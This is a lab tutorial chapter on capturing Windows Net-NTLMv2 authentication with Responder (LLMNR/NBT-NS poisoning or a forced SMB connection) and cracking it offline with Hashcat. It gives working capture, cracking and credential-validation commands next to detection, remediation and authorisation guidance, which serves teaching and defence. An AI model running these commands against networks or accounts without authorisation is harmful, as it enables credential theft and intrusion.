# 07 — Net-NTLMv2 Capture and Cracking

## 1. Understanding Net-NTLMv2

Net-NTLMv2 is a challenge-response authentication mechanism used by Windows systems when authenticating over network protocols such as SMB.

Unlike an NTLM password hash extracted from the SAM database or LSASS memory, Net-NTLMv2 is an authentication response generated during a network authentication exchange.

An attacker who captures this exchange may attempt to recover the original password through offline password cracking.

### 1.1 NTLM Hash versus Net-NTLMv2

These two credential types must not be confused.

| Credential | Description | Typical assessment |
|---|---|---|
| NT hash | Unsalted hash derived from the user's password | Can be used in supported Pass-the-Hash authentication |
| Net-NTLMv1 | Legacy challenge-response authentication material | Can be assessed offline |
| Net-NTLMv2 | Challenge-response authentication material | Can be assessed offline or potentially relayed |
| Plaintext password | Original user password | Can be used for authentication where accepted |

**Important distinction:**

- Pass-the-Hash uses an NT hash.
- Net-NTLMv2 cracking attempts to recover the plaintext password from a captured challenge-response.
- NTLM relay forwards an authentication exchange to another service under suitable conditions.

A captured Net-NTLMv2 response cannot simply be supplied to Impacket's `-hashes` option as though it were an NT hash.

### 1.2 How Net-NTLMv2 Works

A simplified authentication exchange:

1. A client attempts to authenticate to a server.
2. The server sends a random challenge.
3. The client calculates a response using credential-derived material and the challenge.
4. The client sends the response to the server.
5. The server verifies the response using the appropriate account credentials.

The response incorporates information including:

- The user's NT-derived credential material.
- Username and domain information.
- A server challenge.
- A client-generated challenge and additional authentication data.

The server challenge and client challenge make the response different between authentication exchanges.

This means that capturing a response does not reveal the plaintext password directly.

### 1.3 Why Is Net-NTLMv2 Crackable Offline?

The captured response contains enough information for password candidates to be tested offline.

A cracking tool can:

1. Take a candidate password.
2. Derive the corresponding NT hash.
3. Calculate the Net-NTLMv2 response using the captured challenge information.
4. Compare the calculated response with the captured response.
5. Report a match if the values are identical.

The attacker does not need to communicate with the original Windows server during this process.

The strength of the original password is therefore extremely important.

Reference: [MITRE ATT&CK — LLMNR/NBT-NS Poisoning and SMB Relay (T1557.001)](https://attack.mitre.org/techniques/T1557/001/)

---

## 2. Identify Your Attacking Network Interface

Before starting Responder, identify the network interface connected to the authorized lab.

### 2.1 List network interfaces

```bash
ip a
```

A shorter alternative:

```bash
ip -br addr
```

Example output:

```text
lo       UNKNOWN   127.0.0.1/8
eth0     UP        192.168.56.10/24
```

In this example:

- `eth0` is the lab network interface.
- `192.168.56.10` is the assessment machine's IP address.

### 2.2 Check the routing table

```bash
ip route
```

To identify the interface used to reach a particular target:

```bash
ip route get 192.168.56.101
```

Look for the `dev` and `src` values in the output.

Example:

```text
192.168.56.101 dev eth0 src 192.168.56.10
```

This indicates that traffic to the target uses `eth0`, with `192.168.56.10` as the source address.

**Important:** LLMNR and NBT-NS are local-network name-resolution mechanisms. Poisoning-based testing generally requires the assessment machine to be on the relevant local network segment. A routed VPN connection does not automatically carry local broadcast traffic.

---

## 3. Understanding the Two Capture Approaches

There are two important ways to make a Windows system authenticate to a controlled listener.

### 3.1 Direct authentication to a listener

The target is deliberately instructed to access a network resource using the listener's IP address.

For example:

```text
\\192.168.56.10\test
```

This approach does not depend on LLMNR or NBT-NS poisoning because the target already has the listener's IP address.

The SMB authentication exchange can occur before the client discovers that the requested share does not exist.

### 3.2 Name-resolution poisoning

Windows may attempt alternative name-resolution mechanisms when it cannot resolve a hostname through normal DNS.

These include:

| Protocol | Purpose | Default network traffic |
|---|---|---|
| LLMNR | Local-link name resolution | UDP 5355 |
| NBT-NS | NetBIOS name resolution | UDP 137 |
| mDNS | Multicast DNS resolution | UDP 5353 |

Responder can listen for these requests and provide responses that direct a system toward an assessment-controlled service.

This can cause the Windows machine to attempt authentication to the listener.

**Important:** LLMNR/NBT-NS poisoning is one method of inducing authentication, not a requirement for every Net-NTLMv2 capture.

Reference: [MITRE ATT&CK — T1557.001](https://attack.mitre.org/techniques/T1557/001/)

---

## 4. Capturing Net-NTLMv2 with Responder

Responder is a network security assessment tool that supports LLMNR, NBT-NS, mDNS and several authentication services, including SMB.

It can capture NTLM authentication material when a client connects to a service it provides.

Repository:

[Responder — GitHub](https://github.com/lgandx/Responder)

### 4.1 Check Responder options

```bash
responder -h
```

This displays the available options for the installed version.

### 4.2 Analyse network traffic first

Responder provides an analysis mode:

```bash
sudo responder -I eth0 -A
```

Options:

| Option | Purpose |
|---|---|
| `-I eth0` | Selects the network interface |
| `-A` | Enables analysis mode |

Analysis mode allows you to observe relevant name-resolution requests without actively responding to them.

This is useful for understanding whether the lab generates LLMNR or NBT-NS traffic before conducting an authorized poisoning test.

### 4.3 Start Responder in an isolated lab

For an authorized lab where active capture is permitted:

```bash
sudo responder -I eth0
```

Replace `eth0` with your actual interface.

Responder can listen for supported name-resolution requests and provide its authentication services.

When testing, pay attention to the output indicating that the relevant services are listening.

### 4.4 Check for port conflicts

Responder uses several network ports, including SMB-related ports.

Check whether another service is already listening:

```bash
sudo ss -lntup
```

To inspect common ports:

```bash
sudo ss -lntup | grep -E ':(139|445|80|53)\b'
```

If another SMB service is occupying port 445, Responder may not be able to start its SMB listener.

Identify the conflicting service before making changes to your lab configuration.

### 4.5 Trigger authentication from the Windows lab machine

From an authorized Windows command prompt, access the assessment machine's SMB listener:

```cmd
dir \\192.168.56.10\test
```

Replace the IP address with the assessment machine's IP.

The requested share does not need to exist for the authentication exchange to be initiated.

The objective of this controlled test is to observe whether the Windows client attempts NTLM authentication to the listener.

**Important:** An error such as `The network path was not found` or `Access is denied` does not by itself establish whether authentication material was captured. Check the Responder output and logs.

### 4.6 Understand the captured output

A captured Net-NTLMv2 entry generally follows this structure:

```text
username::domain:server_challenge:nt_proof_string:response_blob
```

For example, a synthetic structure:

```text
LABUSER::LAB:1122334455667788:aabbccddeeff00112233445566778899:0101000000000000...
```

The fields are:

| Field | Meaning |
|---|---|
| Username | Account that attempted authentication |
| Domain | Associated Windows domain or workgroup |
| Server challenge | Challenge supplied by the server |
| NT proof string | Cryptographic proof calculated by the client |
| Response blob | Additional challenge-response information |

The response blob is important because it contains information required to verify password candidates.

Do not confuse this format with the 32-character NT hash format discussed in the previous chapter.

### 4.7 Locate Responder logs

Responder normally stores captured authentication material in its `logs` directory.

A common Kali location is:

```bash
/usr/share/responder/logs/
```

Depending on the installation, the directory may be elsewhere.

Locate possible log directories:

```bash
find /usr/share /opt -type d -iname logs 2>/dev/null | grep -i responder
```

List captured files:

```bash
ls -lah /usr/share/responder/logs/
```

Search for Net-NTLMv2 entries:

```bash
grep -R -i "NTLMv2" /usr/share/responder/logs/
```

The exact filenames and output format can vary between versions.

### 4.8 Save the captured response

Copy the complete captured Net-NTLMv2 line into a dedicated file:

```bash
nano netntlmv2.hash
```

Paste the full entry and save it.

Verify that the file contains the expected data:

```bash
cat netntlmv2.hash
```

Check its size:

```bash
wc -c netntlmv2.hash
```

**Do not manually remove the username, domain, challenge, proof string, or response blob.** Hashcat needs the complete supported input format.

---

## 5. Cracking Net-NTLMv2 with Hashcat

Hashcat supports Net-NTLMv2 cracking using:

<badge color="success">Mode 5600</badge>

### 5.1 Confirm the supported hash mode

```bash
hashcat --help | grep -i NetNTLMv2
```

You can also inspect the official example-hash reference:

[Hashcat — Example Hashes](https://hashcat.net/wiki/doku.php?id=example_hashes)

### 5.2 Locate the wordlist

A common Kali Linux wordlist is:

```text
/usr/share/wordlists/rockyou.txt
```

If it is compressed:

```bash
sudo gzip -dk /usr/share/wordlists/rockyou.txt.gz
```

Check that the file exists:

```bash
ls -lh /usr/share/wordlists/rockyou.txt
```

If the wordlist is installed in a different location, find it:

```bash
find /usr/share/wordlists -iname '*rockyou*' 2>/dev/null
```

### 5.3 Basic dictionary attack

```bash
hashcat -m 5600 -a 0 netntlmv2.hash /usr/share/wordlists/rockyou.txt
```

Explanation:

| Option | Meaning |
|---|---|
| `-m 5600` | Selects Net-NTLMv2 |
| `-a 0` | Dictionary attack |
| `netntlmv2.hash` | File containing the captured response |
| `rockyou.txt` | Password candidate list |

Hashcat tests the candidate passwords against the captured authentication material.

### 5.4 Dictionary attack with rules

Password rules modify wordlist candidates to generate additional variations.

For example, a rule may:
- Capitalize the first character.
- Append numbers.
- Append special characters.
- Apply common password transformations.

Locate the installed `best64.rule` file:

```bash
find /usr/share -type f -name best64.rule 2>/dev/null
```

Then run:

```bash
hashcat -m 5600 -a 0 \
netntlmv2.hash \
/usr/share/wordlists/rockyou.txt \
-r /usr/share/hashcat/rules/best64.rule
```

The exact rule-file path depends on the installation.

### 5.5 Display recovered passwords

After a cracking attempt:

```bash
hashcat -m 5600 netntlmv2.hash --show
```

This displays recovered entries from Hashcat's potfile.

To display entries that remain uncracked:

```bash
hashcat -m 5600 netntlmv2.hash --left
```

### 5.6 Monitor cracking progress

```bash
hashcat -m 5600 netntlmv2.hash \
/usr/share/wordlists/rockyou.txt \
--status --status-timer=10
```

This displays status information at regular intervals.

Useful Hashcat options:

| Option | Purpose |
|---|---|
| `--status` | Displays cracking status |
| `--status-timer=10` | Updates status every 10 seconds |
| `--show` | Displays recovered passwords |
| `--left` | Displays hashes not yet recovered |
| `--session=netntlmv2-lab` | Names the cracking session |
| `--restore` | Restores a saved session |

### 5.7 Important: Cracking is not guaranteed

A captured Net-NTLMv2 response does not guarantee that the password can be recovered.

Results depend on:

- Password complexity.
- Password length.
- Wordlist quality.
- Rule coverage.
- Candidate-generation strategy.
- Available computing resources.

A strong, unique password may remain uncracked even after extensive testing.

An uncracked response is still evidence that authentication material was exposed, but it is not evidence that the plaintext password was recovered.

---

## 6. Validating a Recovered Password

If Hashcat recovers a password, the result should be handled carefully.

A recovered password is a candidate credential. It should not automatically be assumed to remain valid.

Possible reasons it may fail:

- The account password has changed.
- The account has been disabled.
- The account is locked.
- The target does not accept the attempted authentication protocol.
- Network access is restricted.
- The recovered entry was copied or interpreted incorrectly.

### 6.1 Validate the credential in the authorized lab

If the assessment scope explicitly permits credential validation, SMB can be used as one validation method.

General syntax:

```bash
smbclient -L //192.168.56.101/ -U 'LABUSER'
```

The tool will prompt for the plaintext password.

For an authorized RDP validation, an appropriate RDP client may be used if the service is enabled and the engagement scope permits it.

### 6.2 Record the validation result

Document:

- Account name.
- Domain.
- Source of the captured authentication exchange.
- Whether the password was recovered.
- Whether the credential was successfully validated.
- Target service used for validation.
- Date and time of the test.

Avoid repeated authentication attempts that could trigger account lockout policies.

Never test recovered credentials against systems outside the agreed assessment scope.

---

## 7. Troubleshooting

| Problem | Possible reason | What to check |
|---|---|---|
| Responder does not start | Incorrect interface or port conflict | Check `ip a` and `ss -lntup` |
| No authentication captured | Target did not connect to the listener | Verify IP, connectivity, and the Windows test |
| No LLMNR/NBT-NS traffic | Protocols disabled or no relevant name-resolution requests | Check network configuration and use analysis mode |
| Responder receives requests but no hash | Request did not lead to authenticated access to a supported service | Review Responder output and service availability |
| Hashcat reports an invalid hash | Incomplete or incorrectly formatted entry | Copy the entire captured line |
| Hashcat cannot find the wordlist | Incorrect path or missing wordlist | Use `find` to locate the file |
| Hashcat completes without recovery | Candidate password not present in tested candidates | Consider password strength and candidate coverage |
| Recovered password fails validation | Password changed or account/service restrictions | Recheck the authorized account and scope |

### 7.1 Check connectivity to the listener

From the Windows lab machine:

```cmd
ping 192.168.56.10
```

On the assessment machine:

```bash
ip route get 192.168.56.101
```

Check whether SMB is listening:

```bash
sudo ss -lntp | grep ':445'
```

### 7.2 Check the captured file format

```bash
head -n 1 netntlmv2.hash
```

Make sure the entry contains all required fields.

Do not add extra command output, timestamps, or explanatory text to the hash file.

---

## 8. Understanding NTLM Relay

Net-NTLMv2 capture and NTLM relay are related, but they are not the same activity.

| Technique | Description |
|---|---|
| Net-NTLMv2 capture | Collects an authentication challenge-response |
| Offline cracking | Attempts to recover the plaintext password |
| NTLM relay | Forwards an authentication exchange to another service under suitable conditions |

Relay does not require recovering the plaintext password.

Whether relay is possible depends on the target service and its security controls, including:

- SMB signing.
- Extended Protection for Authentication (EPA).
- Channel binding where applicable.
- LDAP signing and channel binding.
- Authentication and protocol configuration.

**Important:** SMB signing is a protection against certain SMB relay attacks. It does not prevent an attacker from capturing a Net-NTLMv2 exchange in the first place.

The next chapter will cover NTLM relay in more detail.

Reference: [MITRE ATT&CK — T1557.001](https://attack.mitre.org/techniques/T1557/001/)

---

## 9. Detection and Monitoring

Defenders should monitor unusual name-resolution activity and unexpected NTLM authentication attempts.

### 9.1 Network indicators

| Protocol or port | What to investigate |
|---|---|
| UDP 5355 | Unexpected LLMNR responses |
| UDP 137 | Unexpected NBT-NS responses |
| UDP 5353 | Unexpected mDNS responses |
| TCP 445 | Unexpected SMB authentication to workstations or unknown hosts |

Potential indicators include:

- An endpoint responding to name-resolution requests for many unrelated hostnames.
- An unexpected workstation providing SMB services.
- Multiple clients connecting to the same unfamiliar SMB host.
- NTLM authentication attempts directed to an unexpected device.
- Unusual authentication activity following failed DNS resolution.

These are indicators for investigation, not proof of malicious activity on their own.

### 9.2 Windows and network monitoring

Useful monitoring sources include:

- Network detection and response (NDR).
- Firewall and network traffic logs.
- Endpoint detection and response (EDR).
- DNS and name-resolution telemetry.
- Windows Security logs.
- Sysmon network connection events, where configured.

Sysmon Event ID 3 records network connections when network connection logging is enabled.

### 9.3 MITRE detection guidance

MITRE ATT&CK provides a detection strategy for identifying LLMNR/NBT-NS poisoning and SMB relay activity.

The strategy includes monitoring unusual LLMNR and NBT-NS traffic and correlating it with suspicious authentication and service activity.

Reference:

[MITRE ATT&CK — Detection Strategy DET0462](https://attack.mitre.org/detectionstrategies/DET0462/)

---

## 10. Remediation and Defensive Controls

### 10.1 Disable LLMNR where it is not required

Microsoft provides a Group Policy setting to disable multicast name resolution.

Navigate to:

```text
Computer Configuration
  └── Administrative Templates
      └── Network
          └── DNS Client
              └── Turn off multicast name resolution
```

Set the policy to:

```text
Enabled
```

This disables LLMNR on the Windows DNS client.

Official reference:

[Microsoft — DNS Client Policy CSP](https://learn.microsoft.com/en-us/windows/client-management/mdm/policy-csp-admx-dnsclient)

### 10.2 Disable unnecessary NetBIOS name resolution

Where legacy applications do not require it, disable NetBIOS over TCP/IP through the appropriate network adapter or enterprise configuration policy.

Test compatibility before making changes across production systems.

### 10.3 Improve DNS configuration

Ensure that:

- Internal DNS records are correctly maintained.
- Devices use approved DNS servers.
- Hostnames resolve consistently.
- Users and applications do not rely unnecessarily on fallback name-resolution protocols.

Reliable DNS configuration reduces the need for insecure fallback mechanisms.

### 10.4 Enforce SMB signing

SMB signing helps protect against certain SMB relay and adversary-in-the-middle attacks.

However, it does not stop every form of Net-NTLMv2 capture.

Microsoft documentation:

[Microsoft — Control SMB Signing Behaviour](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-signing)

### 10.5 Reduce NTLM exposure

Where operationally possible:

- Audit NTLM authentication usage.
- Identify applications that still depend on NTLM.
- Restrict NTLM through appropriate domain policies.
- Prefer Kerberos where supported.
- Monitor unexpected NTLM authentication.
- Review the need for NTLM on sensitive services.

### 10.6 Improve password security

Even if an authentication response is captured, strong password policies make offline recovery substantially harder.

Recommended controls include:

- Long, unique passwords.
- Password managers.
- Blocking common and compromised passwords.
- Multi-factor authentication where supported.
- Avoiding password reuse between accounts.
- Monitoring privileged and service accounts.

---

## 11. Practical Assessment Methodology

A professional assessment should document the entire process rather than simply stating that a hash was captured.

### Step 1 — Identify the network environment

Record:

- Assessment interface.
- Assessment IP address.
- Target IP address.
- Network segment.
- Relevant services.

### Step 2 — Identify the authentication opportunity

Determine whether the test involves:

- Direct authentication to a controlled SMB listener.
- LLMNR/NBT-NS name-resolution poisoning.
- Another approved authentication-triggering mechanism.

Record which method was actually used.

### Step 3 — Capture the authentication exchange

Record:

- Responder version.
- Network interface.
- Capture timestamp.
- Account name and domain.
- Whether Net-NTLMv2 material was captured.

Do not publish the actual captured response in the public repository.

### Step 4 — Assess password strength offline

Use an approved wordlist and appropriate rules.

Record:

- Hashcat version.
- Hash mode.
- Wordlist used.
- Rules used.
- Whether the password was recovered.

### Step 5 — Validate only when permitted

If the engagement permits it, validate the recovered password against an authorized service.

Record the result and avoid unnecessary login attempts.

### Step 6 — Assess the business impact

Consider:

- Account privileges.
- Whether the password is reused.
- Whether the account has access to sensitive resources.
- Whether the password was recovered.
- Whether other services accept the credentials.
- Whether relay protections are configured.

### Step 7 — Report remediation

Provide practical recommendations that address the underlying exposure, including name-resolution controls, password security, NTLM reduction, and relay protections.

---

## 12. Key Takeaways

- Net-NTLMv2 is a challenge-response authentication exchange, not an NT hash.
- A captured Net-NTLMv2 response cannot be used directly as a Pass-the-Hash credential.
- Responder can capture authentication material through its supported network services.
- LLMNR/NBT-NS poisoning is one way to induce authentication, but it is not required when the target directly connects to a known listener IP.
- Hashcat mode `5600` is used for Net-NTLMv2.
- Offline cracking does not guarantee password recovery.
- A recovered password should only be validated within the authorized assessment scope.
- SMB signing helps protect against certain relay attacks but does not prevent initial hash capture.
- Disabling unnecessary LLMNR and NetBIOS name resolution reduces exposure.
- Strong, unique passwords make offline cracking significantly more difficult.

---

## 13. Tools Reference

| Tool | Purpose | Link |
|---|---|---|
| Responder | Network name-resolution testing and NTLM authentication capture | [GitHub](https://github.com/lgandx/Responder) |
| Hashcat | Offline password recovery; Net-NTLMv2 mode 5600 | [Official Website](https://hashcat.net/hashcat/) |
| Nmap | Network discovery and service identification | [Official Website](https://nmap.org/) |
| Sysmon | Windows endpoint monitoring | [Microsoft Sysinternals](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) |

---

## 14. References

- [MITRE ATT&CK — LLMNR/NBT-NS Poisoning and SMB Relay (T1557.001)](https://attack.mitre.org/techniques/T1557/001/)
- [MITRE ATT&CK — Detection Strategy DET0462](https://attack.mitre.org/detectionstrategies/DET0462/)
- [Hashcat — Example Hashes](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [Hashcat — Official Documentation](https://hashcat.net/wiki/)
- [Responder — GitHub Repository](https://github.com/lgandx/Responder)
- [Microsoft — DNS Client Policy CSP](https://learn.microsoft.com/en-us/windows/client-management/mdm/policy-csp-admx-dnsclient)
- [Microsoft — SMB Signing](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-signing)
- [Microsoft — Sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon)

---

**Disclaimer:** This material is intended for authorized penetration testing, controlled lab environments, and defensive security validation. Do not capture, retain, crack, or validate authentication material belonging to systems or users without explicit authorization.

**Portfolio note:** Never commit captured Net-NTLMv2 responses, recovered passwords, real usernames, or other sensitive authentication material to a public repository. Use synthetic examples and document only results you have personally validated.
